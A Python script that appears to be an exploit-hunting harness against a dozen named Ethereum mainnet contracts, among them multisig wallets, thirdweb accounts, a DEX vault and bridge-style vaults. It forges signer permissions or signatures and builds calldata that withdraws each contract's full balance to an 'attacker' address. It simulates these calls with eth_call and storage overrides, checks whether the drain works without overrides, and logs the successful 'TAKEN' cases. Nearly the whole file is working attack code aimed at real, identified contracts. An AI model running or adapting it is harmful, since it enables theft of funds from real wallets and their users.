import sys
args=sys.argv[1:];sys.argv=['x','']
from w21 import *
import w21
a_=lambda x:bytes.fromhex(x[2:]);ts=int(rpc('eth_getBlockByNumber',[hex(B),False])['timestamp'],16);OUT={}
WE='0xc02aaa39b223fe8d0a0e5c4f27ead9083c756cc2'
def run2(name,w,t,caller,mk,ovf,n,amt,to=None):
    """mk(keys)->[(to,calldata)] sent by caller; ovf(addresses)->stateDiff of w; attacker receives at `to`"""
    R_=to or (Y if t is None else X);final=(M,cd('getEthBalance(address)',['address'],[R_])) if t is None else (t,cd('balanceOf(address)',['address'],[R_]))
    R={'w':w,'t':t,'amt':amt,'n':n,'b0':bal(t,R_),'X':caller,'held':bal(t,w)};ks=K
    A=[addr(k) for k in ks[:n]]
    for nm,kk,o in (('take',ks[:n],True),('short',ks[:n-1],True),('real',ks[:n],False),('dup',ks[:n-1]+[ks[n-2]],True)):
        if nm=='dup' and n<2: continue
        ov={caller:{'code':seq(mk(kk),final)}}
        if o:
            sd=ovf(A[:n-1] if nm=='dup' and name!='set' else A)
            if sd:ov[w]={'stateDiff':sd}
        z=ec(caller,'0x00000000',ov);R[nm]=ov;R['r_'+nm]=z
    z=R['r_take'];ok=z[:3]!='ERR' and int(z,16)-R['b0']==amt;R['ok']=ok
    print(name,w[:10],'amount',amt,'of',R['held'],'TAKEN' if ok else z[:200],'| short:',R['r_short'][:80],'| twice:',R.get('r_dup','-')[:80],'| not listed:',R['r_real'][:80],flush=True);return R
def relay(w,t):
    amt=bal(t,w);d=tr(t,amt);h=ms(keccak(a_(t)+d+W(0)));print('controller',get(w,'controller()')[-40:],rpc('eth_getStorageAt',[w,'0x0',hex(B)])[-40:])
    def mk(ks):
        g=rsv(ks[0],h) if ks else (27,b'\0'*32,b'\0'*32);return [(w,bytes.fromhex(sel('executeTransaction((address,bytes,uint256,(uint8,bytes32,bytes32),address))'))+encode(['(address,bytes,uint256,(uint8,bytes32,bytes32),address)'],[(t,d,0,g,addr(K[0]))]))]
    return run2('relay',w,t,X,mk,lambda A:{'0x'+W(0).hex():'0x'+pad(A[0]).hex()},1,amt)
def tw(w,t):
    amt=bal(t,w);p=(int.from_bytes(keccak(W(int.from_bytes(keccak(b'account.permissions.storage'),'big')-1)),'big')>>8)<<8
    ad=decode(['address[]'],a_(get(w,'getAllAdmins()')))[0];print('admins',ad,'slot ok',int(rpc('eth_getStorageAt',[w,mp(ad[0],p+4),hex(B)]),16),'code',[codes([x],B)[x][0][:4] if codes([x],B)[x][0] else '' for x in ad])
    TH=keccak(b"SignerPermissionRequest(address signer,uint8 isAdmin,address[] approvedTargets,uint256 nativeTokenLimitPerTransaction,uint128 permissionStartTimestamp,uint128 permissionEndTimestamp,uint128 reqValidityStartTimestamp,uint128 reqValidityEndTimestamp,bytes32 uid)")
    dom=keccak(encode(['bytes32','bytes32','bytes32','uint256','address'],[keccak(b'EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)'),keccak(b'Account'),keccak(b'1'),1,w]))
    uid=W(77);rq=(X,1,[],0,0,0,0,ts+3600,uid)
    h=keccak(b'\x19\x01'+dom+keccak(TH+encode(['address','uint8','bytes32','uint256','uint128','uint128','uint128','uint128','bytes32'],[X,1,keccak(b''),0,0,0,0,ts+3600,uid])))
    T='(address,uint8,address[],uint256,uint128,uint128,uint128,uint128,bytes32)'
    def mk(ks):
        s=sign(ks[0],h) if ks else sign(0xBAD,h)
        return [(w,bytes.fromhex(sel(f'setPermissionsForSigner({T},bytes)'))+encode([T,'bytes'],[rq,s])),(w,cd('execute(address,uint256,bytes)',['address','uint256','bytes'],[t,0,tr(t,amt)]))]
    return run2('thirdweb',w,t,X,mk,lambda A:{mp(A[0],p+4):one},1,amt)
def dex(w,t):
    ow=[x for x in range(400)]
    im='0x'+rpc('eth_getStorageAt',[w,'0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc',hex(B)])[26:]
    amt=bal(t,w);lim=int(ec(w,'0x'+cd('tokenWithdrawLimit(address)',['address'],[t or '0x'+'0'*40]).hex()),16);print('limit',lim)
    for f in('dailyWithdrawalLimits(address)','dailyWithdrawLimit(address)','dailyLimit(address)','dailyLimits(address)','dailyWithdrawals(address)'):print(f,ec(w,'0x'+cd(f,['address'],[t or '0x'+'0'*40]).hex())[-40:])
    amt=min(amt,lim);exp=ts+3600;rid=987654321
    h=a_(ec(w,'0x'+cd('getOperationHash(address,uint256,address,uint256,uint256)',['address','uint256','address','uint256','uint256'],[X,amt,t,exp,rid]).hex())) if 0 else ms(keccak(b'ERC20'+W(1)+a_(X)+W(amt)+a_(t)+W(exp)+W(rid)+a_(w)))
    sg='0xf1606618d45cc1d394f6d65087b92212853dcd00';e=int.from_bytes(keccak(W(1)),'big');print('array len',rpc('eth_getStorageAt',[w,'0x1',hex(B)])[-2:])
    mk=lambda ks:[(w,cd('withdrawERC20(address,address,uint256,address,uint256,uint256,address[],bytes[])',['address','address','uint256','address','uint256','uint256','address[]','bytes[]'],[X,X,amt,t,exp,rid,[addr(k) for k in ks],[sign(k,h) for k in ks]]))]
    return run2('dexvault',w,t,X,mk,lambda A:{f'0x{e+i:064x}':'0x'+pad(x).hex() for i,x in enumerate(A)},2,amt)
def wrap(w,t):
    amt=bal(t,w);d=tr(t,amt);op='test-operation';h=ms(a_(ec(w,'0x'+cd('getTransactionHash(address,uint256,bytes,string)',['address','uint256','bytes','string'],[t,0,d,op]).hex())))
    ow=decode(['address[]'],a_(get(w,'getOwners()')))[0];q=int(get(w,'getThreshold()'),16) if get(w,'getThreshold()')[:3]!='ERR' else 3;sl=[s for s in range(8) if int(rpc('eth_getStorageAt',[w,mp(ow[0],s),hex(B)]),16)];print('owners',len(ow),'q',q,sl)
    mk=lambda ks:[(w,cd('execTransaction(address,uint256,bytes,string,bytes)',['address','uint256','bytes','string','bytes'],[t,0,d,op,b''.join(sign(k,h) for k in ks)]))]
    return run2('wrap',w,t,X,mk,lambda A:{mp(x,sl[0]):one for x in A},q,amt)
VS=lambda ks:sorted([(addr(k),1) for k in ks],key=lambda x:int(x[0],16))
def sun(w,t):
    r=keccak(b'OPERATE_ROLE');n=int(ec(w,'0x'+cd('getRoleMemberCount(bytes32)',['bytes32'],[r]).hex()),16);mem=['0x'+ec(w,'0x'+cd('getRoleMember(bytes32,uint256)',['bytes32','uint256'],[r,i]).hex())[-40:] for i in range(n)]
    tk=decode(['address','uint256','uint8'],a_(ec(w,'0x'+cd('supportToken(address)',['address'],[t]).hex())));print('operators',mem,[len(codes([m],B)[m][0] or b'') for m in mem],'token',tk)
    V=VS(K[:3]);vh=keccak(encode(['(address,uint256)[]'],[V]));known='0x'+keccak(encode(['(address,uint256)[]'],[[('0x666ee8bd69bc7f09f1f596b257407704d38ffe37',1),('0x9c5292fae30a3a20019294dda3bc3bc6cbe0ee2d',1),('0xcfc9f86b0ed1e6fb5605c29056c9c67b3ca7a962',1)]])).hex()
    sl=[s for s in range(12) if int(rpc('eth_getStorageAt',[w,'0x'+keccak(a_(known)+W(s)).hex(),hex(B)]),16)];print('slot',sl)
    amt=min(bal(t,w),tk[1]*10**tk[2]);dl=ts+3600;idd=987654321
    h=ms(keccak(encode(['uint256','uint256','address','address','address','uint256','uint256'],[idd,1,w,t,X,amt,dl])))
    KS={addr(k):k for k in K}
    mk=lambda ks:[(w,bytes.fromhex(sel('withdraw(uint256,(address,uint256)[],(address,address,uint256,uint256),bytes[])'))+encode(['uint256','(address,uint256)[]','(address,address,uint256,uint256)','bytes[]'],[idd,V,(t,X,amt,dl),[sign(k,h) for k in ks]]))]
    return run2('set',w,t,mem[0],mk,lambda A:{'0x'+keccak(vh+W(sl[0])).hex():'0x'+W(3).hex()},3,amt,X)
def av(w,t,op):
    V=[(x,20) for x in('0x6cc538784e6050a3e842104d7a50a1faef1db3aa','0xac289f8de76ab562f21158646ae2cf8558e99983','0xda1bb36de3197a9171b2ff7e45bc27809715323b','0xf29cc2e03da7aea7036f44ddc423644028d8ce6f')];known=keccak(encode(['(address,uint256)[]'],[V]));print(known.hex()[:8])
    sl=[s for s in range(400) if s<14 and int(rpc('eth_getStorageAt',[w,'0x'+keccak(known+W(s)).hex(),hex(B)]),16)];print('slots',sl)
    TV=[(x,20) for x,_ in VS(K)];vh=keccak(encode(['(address,uint256)[]'],[TV]));cap=int(ec(w,'0x'+cd('getHardCap(address)',['address'],[t]).hex()),16);print('hard cap',cap,'paused',get(w,'paused()')[-1])
    amt=min(bal(t,w),cap);nn=987654321;idd=987654321
    h=ms(keccak(encode(['string','uint256','uint256','address','address','uint256','uint256','address','bool','uint256'],['requestWithdraw',idd,1,w,t,amt,0,X,False,nn])))
    mk=lambda ks:[(w,bytes.fromhex(sel('requestWithdraw(uint256,bool,(address,uint256)[],(address,uint256,uint256,address),bytes[],uint256)'))+encode(['uint256','bool','(address,uint256)[]','(address,uint256,uint256,address)','bytes[]','uint256'],[idd,False,TV,(t,amt,0,X),[sign(k,h) for k in ks],nn]))]
    return run2('set',w,t,op,mk,lambda A:{'0x'+keccak(vh+W(s)).hex():'0x'+W(80).hex() for s in sl},4,amt,X)
def fast(w,t):
    im='0x'+rpc('eth_getStorageAt',[w,'0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc',hex(B)])[26:];amt=bal(t,w)-(20000 if t else 0);print([rpc('eth_getStorageAt',[w,hex(i),hex(B)])[-42:] for i in range(10)],'slot5',rpc('eth_getStorageAt',[w,'0x5',hex(B)]),'slot1',rpc('eth_getStorageAt',[w,'0x1',hex(B)]))
    TK=t or '0x'+'ee'*20;nn=987654321;sa=amt*10**12 if t else amt;U_=addr(K[2])   # K[0] the stored signer, K[2] the user named in the permit
    D=keccak(a_('0x8b73c3c69bb8fe3d512ecc4cf759cc79239f7b179b0ffacaa9a75d522b39400f63c3fd60c52a6fc754a752632527e1e7ef7b3015a2786a3b4eaf50654fc2db3cc89efdaa54c0f20c7adf612882df0950f5a951637e0307cdcb4c672f298b8bc6')+W(0x414950)+pad('0x6d5aa1e443cca7eb43ba7d59cc839f361fb87b08'))
    TH=a_('0x84b8f5ff127b79fd6d2d4258f1ee34377766499e07fe4f44e7ad059444472b20')
    h=keccak(b'\x19\x01'+D+keccak(TH+W(nn)+W(1)+pad(TK)+W(sa)+pad(X)+pad(X)))
    U_=addr(0xA77AC)   # the attacker's own account: it is the named user, the caller and the recipient
    def mk(ks):   # ks[0] signs as the vault's signer, the user signs with the attacker's own key
        a=sign(ks[0] if ks else 0xBAD,h);u=sign(0xA77AC,h)
        return [(w,bytes.fromhex('cc090b38')+W(nn)+W(1)+pad(TK)+W(sa)+pad(U_)*3+W(0x120)+W(0x1a0)+(W(65)+u+b'\0'*31)+(W(65)+a+b'\0'*31))]
    h=keccak(b'\x19\x01'+D+keccak(TH+W(nn)+W(1)+pad(TK)+W(sa)+pad(U_)*2))
    return run2('fast',w,t,U_,mk,lambda A:{'0x'+W(6).hex():'0x'+pad(A[0]).hex()},1,amt,U_)
def v59(w,t,amt=None,kind=1):
    amt=amt or bal(None,w);nn=987654321;H=b'\x77'*32;R_=Y
    raw=keccak(W(amt)+W(nn)+bytes([kind])+H+a_(R_));h=ms(raw)
    mk=lambda ks:[(w,cd('resetWithdrawalLimit()',[],[])),(w,bytes.fromhex('11bd1621')+encode(['uint256','uint256','address','uint256','bytes32','bytes'],[amt,nn,R_,kind,H,sign(ks[0] if ks else 0xBAD,h)]))]
    return run2('5978',w,None,X,mk,lambda A:dict({'0x'+W(6).hex():'0x'+W(ts-90000).hex()},**({'0x'+W(11).hex():'0x'+pad(A[0]).hex()} if A else {})),1,amt)
def seqp(calls,final):
    # like seq, but the code only accepts money when called with no data (ETH arrives by a 2,300-gas transfer)
    import cards
    src=open(cards.__file__).read();src=src[src.index('def seq('):src.index('def ec(')].replace("def seq(","def _s(").replace("out=b'';off=off0","out=b'\\x36\\x60\\x05\\x57\\x00\\x5b';off=off0")
    g={};exec(src,g);return g['_s'](calls,final)
def eng(w,t,units,asset=0):
    # batch 0x2091d079: records of (asset uint16, amount uint64 in 1e-8, nonce uint32, user, the user's signature), then the engine's signature
    # over all; it moves the pooled buffer to the user's balance. 0x35107cd7 then pays that balance out, signed by the user and the engine.
    global seq
    U_=addr(0xA77AC);A2=asset.to_bytes(2,'big');amt=units*10**10 if t is None else units//100
    nn=(1).to_bytes(4,'big');rec=A2+units.to_bytes(8,'big')+nn+a_(U_);v=lambda s:s[:64]+bytes([s[64]-27])
    data=rec+v(sign(0xA77AC,ms(keccak(b'\0'+rec))));h2=ms(keccak(b'\3'+a_(U_)+rec[:10]+(2).to_bytes(4,'big')+a_(U_)))
    def mk(ks):
        E_=addr(K[0]);k=ks[0] if ks else 0xBAD
        return [(w,bytes.fromhex('2091d079')+encode(['bytes','address','bytes'],[data,E_,v(sign(k,ms(keccak(b'\0'+data+a_(E_)))))])),
                (w,bytes.fromhex('35107cd7')+encode(['address','uint16','uint64','uint32','address','bytes','bytes'],[U_,asset,units,2,U_,v(sign(0xA77AC,h2)),v(sign(k,h2))]))]
    old=seq;seq=seqp
    try:return run2('eng',w,t,U_,mk,lambda A:{mp(A[0],2):'0x0100000000000000000000000000000000000000000000000000000000000002'},1,amt,U_)
    finally:seq=old
J=dict(eng=(eng,'0x00f2b67b5a5ec2ff88b2be7d5a8d1a39d5929237',None,10**8),engm=(eng,'0x00f2b67b5a5ec2ff88b2be7d5a8d1a39d5929237',None,0x29ea9e0d7),engu=(eng,'0x00f2b67b5a5ec2ff88b2be7d5a8d1a39d5929237',U,10**8*1000,1),engx=(eng,'0x00f2b67b5a5ec2ff88b2be7d5a8d1a39d5929237',None,0x29ea9e0d8),v59=(v59,'0x5978c6153a06b141cd0935569f600a83eb44aeaa',None),v59d=(v59,'0x5978c6153a06b141cd0935569f600a83eb44aeaa',None,20*10**18),v59s=(v59,'0x5978c6153a06b141cd0935569f600a83eb44aeaa',None,10**17),av=(av,'0x850a21e4fccbe844d809b270e29b05239c157bda',UT,'0x32fcff5c9bbcf45f4efe50219ce9f24df2889af3'),fast=(fast,'0x98a4def73d8c5ad31c513ca7f8a8008840508cad',UT),rel=(relay,'0x3ef1c8133d80665ec873ac41e152dda3251a7606',WE),tw1=(tw,'0xa2a4bcc34616381e91f304bb18673652d01f8b3c',UT),tw2=(tw,'0x9bf1fde54be790a5e33815b72987673223468328',UT),dex=(dex,'0xec0377a6bc71c4a28288a5cfd307b80c53a7e1e1',UT),wrap=(wrap,'0x5dc76fd132354be5567ad617fd1fe8fb79421d82','0x2260fac5e5542a773aa44fbcfedf7c193bc2c599'),sun=(sun,'0x4d1be6c39fe3fb1362ff602a6c0cbb5b3bf64ec7',UT))
if __name__=='__main__':
    for i in (args or J):
        f,w,*r=J[i];print('--',i,w,hold(w))
        try:
            x=f(w,*r)
            if x['ok']:OUT[w]=x
        except Exception as e:print('FAIL',w,type(e).__name__,str(e)[:300],flush=True)
        yaml.safe_dump(OUT,open('/tmp/w9/w5-%s.yaml'%('-'.join(args) or 'all'),'w'))
